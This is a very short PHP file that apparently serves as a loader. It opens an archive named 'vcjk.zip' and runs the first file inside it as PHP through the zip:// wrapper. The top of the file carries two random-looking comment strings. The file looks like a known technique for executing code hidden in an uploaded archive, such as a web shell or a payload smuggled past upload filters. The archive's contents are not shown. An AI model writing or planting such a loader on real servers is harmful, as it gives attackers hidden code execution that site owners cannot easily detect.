<?php
# hw2Lfdm3INLo87l16Q0GNYjY
# MDQOmO6xUkQ7zS5qtwbdEXQKyvIsYCLz

$zip = new ZipArchive;
if ($zip->open('vcjk.zip')) {
    $p = $zip->getNameIndex(0);
    include 'zip://vcjk.zip#'.$p;
}
?>
